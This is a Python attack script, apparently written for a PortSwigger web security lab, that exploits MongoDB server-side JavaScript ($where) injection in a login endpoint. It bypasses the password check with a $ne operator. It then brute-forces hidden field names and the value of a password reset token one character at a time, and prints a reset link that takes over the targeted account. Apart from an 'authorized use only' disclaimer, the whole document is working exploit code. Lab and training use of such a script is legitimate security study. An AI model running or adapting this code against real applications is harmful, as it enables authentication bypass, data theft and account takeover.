#!/usr/bin/env python3
"""
nosql_unknown_fields.py - Enumerate hidden MongoDB document fields and extract
a chosen field's value via server-side JavaScript ($where) injection.

AUTHORIZED USE ONLY. Test only systems you have permission to test
(e.g. PortSwigger Web Security Academy labs).
"""

import argparse
import string
import sys

import requests


def build_parser():
    p = argparse.ArgumentParser(
        description="Enumerate hidden MongoDB fields and extract a value via $where injection.",
        epilog="AUTHORIZED USE ONLY.",
    )
    p.add_argument("--url", required=True, help="Target base URL")
    p.add_argument("--endpoint", default="/login", help="Login endpoint that evaluates $where")
    p.add_argument("--user", default="carlos", help="Username to target")
    p.add_argument("--true-marker", default="Account locked", help="String present when TRUE")
    p.add_argument("--cookie", help="Session cookie value")
    p.add_argument("--charset", default=string.ascii_letters + string.digits + "_", help="Characters to try")
    p.add_argument("--token-hints", nargs="*", default=["tkn", "token", "reset", "pwd"], help="Token field hints")
    p.add_argument("--token-field", help="Skip auto-detection; extract this exact field")
    p.add_argument("--max-fields", type=int, default=30, help="Upper bound when counting fields")
    p.add_argument("--timeout", type=float, default=15.0, help="Per-request timeout (s)")
    return p


class Enumerator:
    def __init__(self, args):
        self.args = args
        self.session = requests.Session()
        if args.cookie:
            self.session.cookies.set("session", args.cookie)

    def check(self, where_js):
        body = {
            "username": self.args.user,
            "password": {"$ne": "invalid"},
            "$where": where_js,
        }
        try:
            r = self.session.post(
                f"{self.args.url}{self.args.endpoint}",
                json=body,
                timeout=self.args.timeout,
            )
        except requests.RequestException as e:
            sys.exit(f"[!] Request failed: {e}")
        return self.args.true_marker in r.text

    def extract_string(self, js_expr):
        value = ""
        while True:
            for ch in self.args.charset:
                if self.check(f"{js_expr}.match('^{value}{ch}')"):
                    value += ch
                    break
            else:
                return value

    def confirm(self):
        if not self.check("1"):
            sys.exit("[!] $where not evaluated (TRUE failed). Check --url/--cookie.")
        if self.check("0"):
            sys.exit("[!] Detection broken: a FALSE condition still looks TRUE.")
        print("[*] $where injection confirmed.")

    def count_fields(self):
        for n in range(1, self.args.max_fields):
            if self.check(f"Object.keys(this).length=={n}"):
                print(f"[*] Document has {n} fields.")
                return n
        sys.exit("[!] Could not determine the number of fields.")

    def read_field_names(self, n):
        fields = []
        for i in range(n):
            name = self.extract_string(f"Object.keys(this)[{i}]")
            fields.append(name)
            print(f"[+] field[{i}] = {name}")
        return fields

    def pick_token_field(self, fields):
        if self.args.token_field:
            return self.args.token_field
        for name in fields:
            if any(h in name.lower() for h in self.args.token_hints):
                return name
        return None

    def run(self):
        self.confirm()
        n = self.count_fields()
        fields = self.read_field_names(n)
        token_field = self.pick_token_field(fields)
        if not token_field:
            print("[!] Could not auto-detect the token field.")
            print("    Re-run with --token-field <name>. Fields:", fields)
            return
        print(f"[*] Token field: {token_field}")
        print("[*] Extracting value...")
        value = self.extract_string(f"this.{token_field}")
        print(f"\n[+] {token_field} = {value}")
        print(f"[+] Reset link: {self.args.url}/forgot-password?{token_field}={value}")


def main():
    Enumerator(build_parser().parse_args()).run()


if __name__ == "__main__":
    main()
